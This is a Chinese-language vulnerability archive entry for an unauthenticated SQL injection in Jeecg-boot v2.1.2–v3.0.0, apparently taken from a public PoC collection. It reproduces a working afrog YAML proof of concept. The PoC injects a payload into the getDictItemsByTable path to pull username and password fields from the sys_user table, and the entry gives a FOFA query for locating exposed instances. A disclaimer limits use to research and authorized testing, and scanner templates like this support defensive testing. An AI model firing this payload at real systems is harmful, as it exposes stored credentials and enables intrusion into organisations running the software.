---
title: 'jeecg-boot-get-dict-items-by-table-sqli: Jeecg-boot v2.1.2-v3.0.0 后台未授权SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: jeecg
product: Jeecg-boot
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jeecg-boot-get-dict-items-by-table-sqli.yaml
biupoc_url: https://poc.biu.life/ti/n8vDdo4anSX-2aTxWdWeIepE66R6TyHi1o-zhw4qhxUtPzc-nyhH__nC4BSWzEfkfxFqeYDGpfk_xB39ZSkZfHJj6c7GejTTJilfRY3So-F_Wsd9I3m-dXh_Axmqe6Gf53xgO-2DjMBI9tVf_50W_gg2jA
references:
- https://buaq.net/go-208054.html
- https://github.com/jisi-001/CVE-2024-48307POC
- https://developer.aliyun.com/article/1505047
- https://novysodope.github.io/2020/12/03/41/
- https://www.oscs1024.com/hd/MPS-2022-64236
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/JeecgBoot/JeecgBoot%E6%8E%A5%E5%8F%A3getTotalData%E5%AD%98%E5%9C%A8%E6%9C%AA%E6%8E%88%E6%9D%83SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E(CVE-2024-48307).md
---

# jeecg-boot-get-dict-items-by-table-sqli: Jeecg-boot v2.1.2-v3.0.0 后台未授权SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/n8vDdo4anSX-2aTxWdWeIepE66R6TyHi1o-zhw4qhxUtPzc-nyhH__nC4BSWzEfkfxFqeYDGpfk_xB39ZSkZfHJj6c7GejTTJilfRY3So-F_Wsd9I3m-dXh_Axmqe6Gf53xgO-2DjMBI9tVf_50W_gg2jA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Jeecg-boot
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Jeecg-boot v2.1.2-v3.0.0 后台未授权SQL注入漏洞存在未授权注入漏洞，可以未授权构造sql语句，获取信息。fofa-query: title=="JeecgBoot 企业级低代码平台"

## PoC

```yaml
id: jeecg-boot-get-dict-items-by-table-sqli

info:
  name: Jeecg-boot v2.1.2-v3.0.0 后台未授权SQL注入漏洞
  author: free2e
  severity: high
  verified: true
  description: |-
    Jeecg-boot v2.1.2-v3.0.0 后台未授权SQL注入漏洞存在未授权注入漏洞，可以未授权构造sql语句，获取信息。
    fofa-query: title=="JeecgBoot 企业级低代码平台"
  affected: Jeecg-boot v2.1.2-v3.0.0
  solutions: https://github.com/jeecgboot/jeecg-boot/commit/
  reference:
    - https://xz.aliyun.com/t/13186?time__1311=mqmxnDBDcD2A0%3DGODlxGORzQb%3Dqj2YS20iD&alichlgref=https%3A%2F%2Fwww.google.com.hk%2F
  tags: Jeecg-boot,sqli,unauthorized,unauth
  created: 2024/04/02

rules:
  r0:
    request:
      method: GET
      path: /jeecg-boot//sys/ng-alain/getDictItemsByTable/' from sys_user/*, '/x.js
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'"username":') &&
      response.body.bcontains(b'"password":') &&
      response.body.bcontains(b'"create_time":')
  r1:
    request:
      method: GET
      path: //sys/ng-alain/getDictItemsByTable/' from sys_user/*, '/x.js
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'"username":') &&
      response.body.bcontains(b'"password":') &&
      response.body.bcontains(b'"create_time":')
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_jeecg-boot-get-dict-items-by-table-sqli-jeecg-boot-v2-1-2-v3-0-0-后台未授权sql注入漏洞.yaml`](../../pocs/2025/2025_jeecg-boot-get-dict-items-by-table-sqli-jeecg-boot-v2-1-2-v3-0-0-后台未授权sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jeecg-boot-get-dict-items-by-table-sqli.yaml
- https://buaq.net/go-208054.html
- https://github.com/jisi-001/CVE-2024-48307POC
- https://developer.aliyun.com/article/1505047
- https://novysodope.github.io/2020/12/03/41/
- https://www.oscs1024.com/hd/MPS-2022-64236
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/JeecgBoot/JeecgBoot%E6%8E%A5%E5%8F%A3getTotalData%E5%AD%98%E5%9C%A8%E6%9C%AA%E6%8E%88%E6%9D%83SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E(CVE-2024-48307).md
